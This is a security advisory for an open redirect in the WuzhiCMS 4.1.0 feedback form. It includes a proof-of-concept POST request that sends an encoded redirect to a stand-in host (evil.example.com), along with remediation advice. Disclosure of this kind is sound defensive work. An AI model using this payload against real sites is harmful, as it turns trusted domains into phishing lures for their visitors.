# WuzhiCMS 4.1.0 — Feedback Form Open Redirect (VULN-020)

| Field | Value |
|-------|-------|
| **Vendor** | WuzhiCMS / 五指 CMS |
| **Product** | WuzhiCMS |
| **Version** | 4.1.0 (and likely earlier) |
| **Type** | Open Redirect (CWE-601) |
| **Authentication** | None (unauthenticated) |

## Summary

The public feedback/contact form accepts an encrypted `form[forward]` field. When decrypted server-side, it is used as a post-submit redirect target without domain validation, enabling open redirect to arbitrary external URLs.

## Affected endpoint

```
POST /index.php?m=feedback&f=index&v=contact
Parameter: form[forward]=ENCODED_URL
```

The `form[forward]` value is produced by the application's `encode()` function using site `_KEY`.

## Proof of Concept

Generate `form[forward]` on target instance (requires `_KEY`), then submit:

```http
POST /index.php?m=feedback&f=index&v=contact HTTP/1.1
Host: TARGET
Content-Type: application/x-www-form-urlencoded
Connection: close

submit=1&form[linkman]=poc&form[email]=poc@test.com&form[content]=test&form[forward]=ENCODED_https://evil.example.com/poc-feedback
```

**Expected:** Response contains `gotourl('https://evil.example.com/poc-feedback')`.

## Impact

Unauthenticated open redirect suitable for phishing campaigns using a trusted domain.

## Remediation

- Validate decrypted redirect URL against same-origin whitelist.
- Do not accept external URLs in `form[forward]`.

## References

- Verified on WuzhiCMS 4.1.0 (2026-05-29)
- Full PoC report: `POC_VERIFICATION_REPORT.md` §10
